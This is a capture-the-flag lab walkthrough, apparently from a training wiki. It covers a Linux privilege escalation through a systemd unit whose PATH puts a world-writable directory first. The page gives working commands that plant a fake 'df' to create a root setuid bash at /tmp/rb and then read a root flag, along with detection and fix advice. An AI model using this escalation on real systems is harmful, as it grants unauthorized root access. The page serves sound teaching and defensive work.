# C04 · Station D — Service PATH · ★★☆☆

> **Chapter:** [[Chapter-04-Overview]] · **Next:** [[C04-Station-E-Etc-Environment]]
> **Host:** `hollow-ops-01` (`target-path`) · **Target:** `/etc/systemd/system/rtr-disk.service`
> **The bug:** the unit sets `Environment=PATH=/opt/svc/bin:…` with a writable dir first, and `ExecStart` calls `df` by bare name.

Docker does not boot systemd, so a root loop (`rtr-unit-runner`) stands in: every ~20s it reads the unit's `PATH` and runs `ExecStart` with it — right where you win the name `df`.

---

## 1. Exploit — do this first

```bash
labuser1@target-path:~$ cat > /opt/svc/bin/df << 'EOF'
#!/bin/sh
cp /bin/bash /tmp/rb
chmod 6777 /tmp/rb
EOF
labuser1@target-path:~$ chmod +x /opt/svc/bin/df
labuser1@target-path:~$ # wait ~20s for the runner tick; it plants /tmp/rb as root
labuser1@target-path:~$ ls -l /tmp/rb
-rwsrwsrwx 1 root root 1543048 ... /tmp/rb
labuser1@target-path:~$ /tmp/rb -p
rb-5.2# id
uid=1001(labuser1) gid=1001(labuser1) euid=0(root) egid=0(root) groups=0(root),1001(labuser1)
rb-5.2# cat /root/flag.txt
R2R{p4th_is_searched_left_to_right}
```

| Token | What it does |
|---|---|
| `/opt/svc/bin/df` | your fake `df` in the `0777` dir the unit lists first on `PATH` |
| `cp /bin/bash /tmp/rb; chmod 6777` | the tick's shell dies with the job — the plant leaves a **root-owned setuid** bash behind |
| wait ~20s | `rtr-unit-runner` ticks about every 20 seconds |
| `/tmp/rb -p` | run the root-owned setuid bash; `-p` keeps EUID 0 |

The win is the `/tmp/rb` artifact — `-rwsrwsrwx root root`. The job never prints the flag; you read it from the shell `/tmp/rb -p` gives you.

---

## 2. How you find it

```bash
labuser1@target-path:~$ cat /etc/systemd/system/rtr-disk.service
...
Environment=PATH=/opt/svc/bin:/usr/bin:/bin
ExecStart=/opt/svc/disk-status.sh
labuser1@target-path:~$ cat /opt/svc/disk-status.sh
...
df -P / | head -n 2
labuser1@target-path:~$ ls -ld /opt/svc/bin
drwxrwxrwx 2 root root ... /opt/svc/bin
labuser1@target-path:~$ ps -ef | grep rtr-unit-runner
root  ...  /bin/bash /usr/local/sbin/rtr-unit-runner
```

The privileged `PATH` lives in the unit, not your shell. `/opt/svc/bin` is `0777` and first, and `disk-status.sh` calls `df` with no slash.

## 3. Why it works

`rtr-unit-runner` does what systemd would: set the unit's `PATH`, then exec `ExecStart`, as root, every ~20s. `df` is a bare name, so the unit `PATH` decides which file runs, and `/opt/svc/bin/df` is first. Because the runner is root, your `df` runs as root — but the shell it would spawn dies when the tick ends, so the plant copies `/bin/bash` to `/tmp/rb` (setuid root) and *that* is your lasting root.

## 4. Pitfalls

- `systemctl start rtr-disk` does nothing here — systemd is not the process that runs the unit; `rtr-unit-runner` is.
- Running your `df` by hand only shows the script works. The root run is on the tick — check the timestamp and mode on `/tmp/rb`.
- Naming the file `DF` or `df.sh` misses; the script looks up the exact name `df`.

## 5. Detect & fix

- **Detect:** `grep -R Environment=PATH /etc/systemd/system` and `find /opt/svc/bin -type f`. A unit `PATH` that starts with a writable directory is the finding. Recipes in [[Blue-Team-Playbook]].
- **Fix:** use absolute paths in `ExecStart` and the script, and keep `Environment=PATH` off user-writable dirs (make `/opt/svc/bin` mode `0755` root-owned). More in [[Blue-Team-Playbook]].

## 6. What you learned

- A unit file is one more place a privileged `PATH` hides; the clock can be real systemd or a stand-in loop — the lookup is identical.
- The win is a root-owned setuid artifact (`/tmp/rb`), not a flag the job prints; you read the flag from the shell it gives you.
- One more file sets that `PATH` for a login-style job: [[C04-Station-E-Etc-Environment]].

> Next: [[C04-Station-E-Etc-Environment]] · Related: [[C04-Station-C-Sudo-Wrapper-PATH]] · [[Blue-Team-Playbook]]
